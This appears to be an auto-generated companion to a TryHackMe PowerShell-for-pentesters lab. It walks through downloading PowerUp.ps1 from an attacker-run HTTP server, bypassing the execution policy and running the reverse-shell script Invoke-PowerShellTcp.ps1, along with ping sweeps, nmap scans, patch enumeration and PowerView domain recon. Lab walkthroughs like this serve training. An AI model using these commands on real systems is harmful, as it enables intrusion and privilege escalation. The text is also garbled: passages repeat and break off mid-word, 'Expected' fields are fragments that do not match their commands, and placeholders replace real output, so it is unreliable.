# PowerShell for Pentesters

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5039A95964319589`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: PowerShell for Pentesters.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/PowerShell%20for%20Pentesters.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Whether you have direct shell access and try to live off the land or use a command control infrastructure such as Covenant, PowerShell is a powerful tool to master. This section will cover the basics of PowerShell that will be useful in any engagement. If you do not feel comfortable using PowerShell, please consider revisiting the “Hacking with PowerShell” room. As you have probably noticed, most of the command-line portions of penetration test training focus on using Linux. However, most systems used within a corporate environment are Windows; thus, it is important that the Red Team member feels at home in both operating systems. There are several PowerShell scripts useful in penetration te

## Concept

Whether you have direct shell access and try to live off the land or use a command control infrastructure such as Covenant, PowerShell is a powerful tool to master. This section will cover the basics of PowerShell that will be useful in any engagement. If you do not feel comfortable using PowerShell, please consider revisiting the “Hacking with PowerShell” room. As you have probably noticed, most of the command-line portions of penetration test training focus on using Linux. However, most systems used within a corporate environment are Windows; thus, it is important that the Red Team member feels at home in both operating systems. There are several PowerShell scripts useful in penetration te

## Objective

Reproduce the documented solution for PowerShell for Pentesters and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Manipulating files
- Manipulating files (command 2)
- Manipulating files (command 3)
- Downloading files

## Tools

nmap, wget, python, file, john

## Phases

### analysis: Manipulating files

The "Start-Process" command can be used to start a process. You can see an example below for notepad.exe. Get-Process Get-Process is useful to list all running processes. It can also be used with the “-name” parameter to filter for a specific process name. Especially with command outputs that may be difficult to read or need further processing appending the “Export-Csv” command will create a CSV file with the output of the first command. Get-Content Similar to “cat” on Linux and “type” on the Wi

Documented artifact:
open calc

PS C:\Users\User> Start-Process calc.exe

**Expected:** outputs that may be difficult to read or need further processing appending the “Export-Csv” command will create a CSV file with the output of the first command.

### analysis: Manipulating files (command 2)

The "Start-Process" command can be used to start a process. You can see an example below for notepad.exe. Get-Process Get-Process is useful to list all running processes. It can also be used with the “-name” parameter to filter for a specific process name. Especially with command outputs that may be difficult to read or need further processing appending the “Export-Csv” command will create a CSV file with the output of the first command. Get-Content Similar to “cat” on Linux and “type” on the Wi

Documented artifact:
get process

PS C:\Users\User> Get-Process -Name CalculatorApp

Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
    613      44    31688      85300       0.97  16352   1 CalculatorApp

**Expected:** outputs that may be difficult to read or need further processing appending the “Export-Csv” command will create a CSV file with the output of the first command.

### analysis: Manipulating files (command 3)

The "Start-Process" command can be used to start a process. You can see an example below for notepad.exe. Get-Process Get-Process is useful to list all running processes. It can also be used with the “-name” parameter to filter for a specific process name. Especially with command outputs that may be difficult to read or need further processing appending the “Export-Csv” command will create a CSV file with the output of the first command. Get-Content Similar to “cat” on Linux and “type” on the Wi

Documented artifact:
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Users\Walter> cd Desktop
PS C:\Users\Walter\Desktop> dir

    Directory: C:\Users\Walter\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        6/21/2016   3:36 PM            527 EC2 Feedback.website
-a----        6/21/2016   3:36 PM            554 EC2 Microsoft Windows Guide.website
-a----        5/15/2021  12:10 PM         791195 powerview.ps1

PS C:\Users\Walter\Desktop> Get-Process

Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
    149      10    17088      14288              3092   0 amazon-ssm-agent
    448      26     8868      21556       0.77   5708   2 cleanmgr
     80       5      860       1452              2788   0 CompatTelRunner
     83       5      876       3784              4684   0 CompatTelRunn

**Expected:** outputs that may be difficult to read or need further processing appending the “Export-Csv” command will create a CSV file with the output of the first command.

### analysis: Downloading files

There are numerous ways to download files from a remote server using PowerShell. One of the quickest ways can be seen below. This will connect to the remote host ({target_ip} in this case) and download the meterpreter-64.ps1. The file is saved as “meterpreter.ps1”. The screenshot below shows a sample lab setup used with Kali running a Python HTTP server on port 8888 (python3 -m http.server 8888). Once the script has been downloaded, you may run into the first related to PowerShell: ExecutionPolicy.

Documented artifact:
┌──(kali㉿kali)-[~/Downloads/pentest_python]
└─$ python3 -m http.server     
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
{target_ip} - - [04/Oct/2022 16:59:33] "GET /THMlogo.png HTTP/1.1" 200 -
{target_ip} - - [04/Oct/2022 17:01:28] "GET /THMlogo.png HTTP/1.1" 200 -
{target_ip} - - [04/Oct/2022 17:01:46] "GET /THMlogo.png HTTP/1.1" 200 -

PS C:\Users\Walter\Desktop> cd ..
PS C:\Users\Walter> (New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:8000/THMlogo.png', 'THMlogo.png')
PS C:\Users\Walter> dir

    Directory: C:\Users\Walter

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---        5/14/2021   7:54 PM                3D Objects
d-r---        5/14/2021   7:54 PM                Contacts
d-r---        10/4/2022   8:05 PM                Desktop
d-r---        5/14/2021   7:54 PM                Documents
d-r---        5/14/2021   7:54 PM                Downloads
d-r-

**Expected:** PS C:\Users\Walter> Set-ExecutionPolicy Bypass -Scope Process

Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution policy might expose
you to the security risks described in the about_Execution_Policies help topic at
https:/go.microsoft.com/fwlink/?LinkID=135170. Do you want to change the execution policy?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "N"): A
PS C:\Users\Walter> .\PowerUp.ps1

### analysis: Downloading files (command 2)

There are numerous ways to download files from a remote server using PowerShell. One of the quickest ways can be seen below. This will connect to the remote host ({target_ip} in this case) and download the meterpreter-64.ps1. The file is saved as “meterpreter.ps1”. The screenshot below shows a sample lab setup used with Kali running a Python HTTP server on port 8888 (python3 -m http.server 8888). Once the script has been downloaded, you may run into the first related to PowerShell: ExecutionPolicy.

Documented artifact:
┌──(kali㉿kali)-[~/corp]
└─$ ls         
hash.txt  hello.c  hello.exe  Invoke-Kerberoast.ps1  PowerUp.ps1
                                                                                                             
┌──(kali㉿kali)-[~/corp]
└─$ python3 -m http.server 
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
{target_ip} - - [04/Oct/2022 17:06:09] "GET /PowerUp.ps1 HTTP/1.1" 200 -

PS C:\Users\Walter> (New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:8000/PowerUp.ps1', 'PowerUp.ps1')
PS C:\Users\Walter> dir

    Directory: C:\Users\Walter

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---        5/14/2021   7:54 PM                3D Objects
d-r---        5/14/2021   7:54 PM                Contacts
d-r---        10/4/2022   8:05 PM                Desktop
d-r---        5/14/2021   7:54 PM                Documents
d-r---        5/14/2021   7:54 PM                Dow

**Expected:** PS C:\Users\Walter> Set-ExecutionPolicy Bypass -Scope Process

Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution policy might expose
you to the security risks described in the about_Execution_Policies help topic at
https:/go.microsoft.com/fwlink/?LinkID=135170. Do you want to change the execution policy?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "N"): A
PS C:\Users\Walter> .\PowerUp.ps1

### analysis: Downloading files (command 3)

There are numerous ways to download files from a remote server using PowerShell. One of the quickest ways can be seen below. This will connect to the remote host ({target_ip} in this case) and download the meterpreter-64.ps1. The file is saved as “meterpreter.ps1”. The screenshot below shows a sample lab setup used with Kali running a Python HTTP server on port 8888 (python3 -m http.server 8888). Once the script has been downloaded, you may run into the first related to PowerShell: ExecutionPolicy.

Documented artifact:
PS C:\Users\Walter> powershell -ExecutionPolicy Bypass -File .\Invoke-PowerShellTcp.ps1

**Expected:** PS C:\Users\Walter> Set-ExecutionPolicy Bypass -Scope Process

Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution policy might expose
you to the security risks described in the about_Execution_Policies help topic at
https:/go.microsoft.com/fwlink/?LinkID=135170. Do you want to change the execution policy?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "N"): A
PS C:\Users\Walter> .\PowerUp.ps1

### recon: System Reconnaissance

While several PowerShell scripts are readily available for reconnaissance, these may be flagged by the antivirus installed on the target system. Finding Missing Patches The patch level of the target system will have an impact on the steps following the initial compromise. Having an idea about the potentially missing patches could help the red teamer identify a possible privilege escalation path or even provide further information about the target system. The “Get-Hotfix” command can be used to e

Documented artifact:
PS C:\Users\Walter> Get-HotFix

Source        Description      HotFixID      InstalledBy          InstalledOn
------        -----------      --------      -----------          -----------
WATCHMAN-DC   Update           KB4601555     NT AUTHORITY\SYSTEM  3/11/2021 12:00:00 AM
WATCHMAN-DC   Update           KB4470502     NT AUTHORITY\SYSTEM  12/12/2018 12:00:00 AM
WATCHMAN-DC   Security Update  KB4470788     NT AUTHORITY\SYSTEM  12/12/2018 12:00:00 AM
WATCHMAN-DC   Update           KB4480056     NT AUTHORITY\SYSTEM  1/9/2019 12:00:00 AM
WATCHMAN-DC   Update           KB4486153     NT AUTHORITY\SYSTEM  3/11/2021 12:00:00 AM
WATCHMAN-DC   Security Update  KB4493510     NT AUTHORITY\SYSTEM  4/21/2019 12:00:00 AM
WATCHMAN-DC   Security Update  KB4499728     NT AUTHORITY\SYSTEM  5/15/2019 12:00:00 AM
WATCHMAN-DC   Security Update  KB4504369     NT AUTHORITY\SYSTEM  6/12/2019 12:00:00 AM
WATCHMAN-DC   Security Update  KB4512577     NT AUTHORITY\SYSTEM  9/11/2019 12:00:00

**Expected:** output the result of the Get-Hotfix command in a list format and grep it further using the “findstr” command.

### recon: System Reconnaissance (command 2)

While several PowerShell scripts are readily available for reconnaissance, these may be flagged by the antivirus installed on the target system. Finding Missing Patches The patch level of the target system will have an impact on the steps following the initial compromise. Having an idea about the potentially missing patches could help the red teamer identify a possible privilege escalation path or even provide further information about the target system. The “Get-Hotfix” command can be used to e

Documented artifact:
PS C:\Users\Walter> Get-HotFix | Format-List | findstr InstalledOn
InstalledOn         : 3/11/2021 12:00:00 AM
InstalledOn         : 12/12/2018 12:00:00 AM
InstalledOn         : 12/12/2018 12:00:00 AM
InstalledOn         : 1/9/2019 12:00:00 AM
InstalledOn         : 3/11/2021 12:00:00 AM
InstalledOn         : 4/21/2019 12:00:00 AM
InstalledOn         : 5/15/2019 12:00:00 AM
InstalledOn         : 6/12/2019 12:00:00 AM
InstalledOn         : 9/11/2019 12:00:00 AM
InstalledOn         : 9/6/2019 12:00:00 AM
InstalledOn         : 10/9/2019 12:00:00 AM
InstalledOn         : 11/13/2019 12:00:00 AM
InstalledOn         : 1/13/2021 12:00:00 AM
InstalledOn         : 3/18/2020 12:00:00 AM
InstalledOn         : 4/15/2020 12:00:00 AM
InstalledOn         : 7/15/2020 12:00:00 AM
InstalledOn         : 6/10/2020 12:00:00 AM
InstalledOn         : 8/12/2020 12:00:00 AM
InstalledOn         : 9/9/2020 12:00:00 AM
InstalledOn         : 3/11/2021 12:00:00 AM
InstalledOn         : 10/14/20

**Expected:** output the result of the Get-Hotfix command in a list format and grep it further using the “findstr” command.

### recon: System Reconnaissance (command 3)

While several PowerShell scripts are readily available for reconnaissance, these may be flagged by the antivirus installed on the target system. Finding Missing Patches The patch level of the target system will have an impact on the steps following the initial compromise. Having an idea about the potentially missing patches could help the red teamer identify a possible privilege escalation path or even provide further information about the target system. The “Get-Hotfix” command can be used to e

Documented artifact:
PS C:\Users\Walter> Get-HotFix | Format-Table HotFixID

HotFixID
--------
KB4601555
KB4470502
KB4470788
KB4480056
KB4486153
KB4493510
KB4499728
KB4504369
KB4512577
KB4512937
KB4521862
KB4523204
KB4535680
KB4539571
KB4549947
KB4558997
KB4562562
KB4566424
KB4570332
KB4577586
KB4577667
KB4587735
KB4589208
KB4598480
KB4601393
KB5000859
KB5001568

**Expected:** output the result of the Get-Hotfix command in a list format and grep it further using the “findstr” command.

### recon: Network Reconnaissance

The following command can be used to ping a given IP range. In this example, we will ping the IP addresses from {target_ip} to {target_ip} The first part of the command, delimited by the "|" character, sets the range for the last octet. The second part generates and prints the IP address to be used and pipes it to the command line. Finally, the last part greps lines that include the “TTL” string. A similar command can be built using the existing socket and TCP client functions. In the example below,

Documented artifact:
PS C:\Users\Walter> 1..15 | %{echo "10.0.2.$_";ping -n 1 10.0.2.$_ | Select-String ttl}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}

PS C:\Users\Walter> 210..225 | %{echo "10.11.81.$_";ping -n 1 10.11.81.$_ | Select-String ttl}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}

Reply from {target_ip}: bytes=32 time=204ms TTL=63
{target_ip}
{target_ip}
{target_ip}
{target_ip}
{target_ip}

**Expected:** ┌──(kali㉿kali)-[~/Downloads/pentest_python/pentest_ps]
└─$ sudo nmap -sC -sV -T4 -A -Pn -sS -n {target_ip} 
[sudo] password for kali: 
Starting Nmap 7.92 ( https://nmap.org ) at 2022-10-04 18:03 EDT
Nmap scan report for {target_ip}
Host is up (0.20s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH for_Windows_7.7 (protocol 2.0)
| ssh-hostkey: 
|   2048 cb:59:21:31:e8:77:60:2e:36:4b:67:1d:14:14:77:0b (RSA)
|   256 e9:29:1a:ae:f1:f0:79:9f:4d:1c:49:68:1a:8c:a8:42 (ECDSA)
|_  256 f5:fe:a2:7b:a4:98:a8:85:55:33:02:5d:6b:cb:ab:62 (ED25519)
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2022-10-04 22:03:38Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WATCH.local, Site: Default-First-Site-Name)
445/tcp

### analysis: Using PowerView

PowerView is one of the most effective ways to gather information on the domain. The module can be downloaded from https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1 Remember that you may need to bypass the execution policy to be able to run the script. We can now use PowerView.ps1 to obtain more information on the domain configuration and users. Get-NetDomainController This command will collect information on the domain controller. Knowing the IP address of the domain c

Documented artifact:
┌──(kali㉿kali)-[~/Downloads/pentest_python/pentest_ps]
└─$ wget https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1   
--2022-10-04 18:16:13--  https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... {target_ip}, {target_ip}, {target_ip}, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|{target_ip}|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 770279 (752K) [text/plain]
Saving to: ‘PowerView.ps1’

PowerView.ps1               100%[========================================>] 752.23K  --.-KB/s    in 0.06s   

2022-10-04 18:16:13 (11.7 MB/s) - ‘PowerView.ps1’ saved [770279/770279]

                                                                                                             
┌──(kali㉿kali)-[~/Downloads/pentest_python/pentest_ps]
└─$ ls         
PowerView.ps1

**Expected:** output can be intimidating, so you may consider exporting the output to a .

### analysis: Using PowerView (command 2)

PowerView is one of the most effective ways to gather information on the domain. The module can be downloaded from https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1 Remember that you may need to bypass the execution policy to be able to run the script. We can now use PowerView.ps1 to obtain more information on the domain configuration and users. Get-NetDomainController This command will collect information on the domain controller. Knowing the IP address of the domain c

Documented artifact:
PS C:\Users\Walter> Get-NetUser -Properties description

description
-----------
Built-in account for administering the computer/domain
Built-in account for guest access to the computer/domain

Key Distribution Center Service Account

IDF-17828290

**Expected:** output can be intimidating, so you may consider exporting the output to a .

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `PowerShell for Pentesters.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/PowerShell%20for%20Pentesters.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
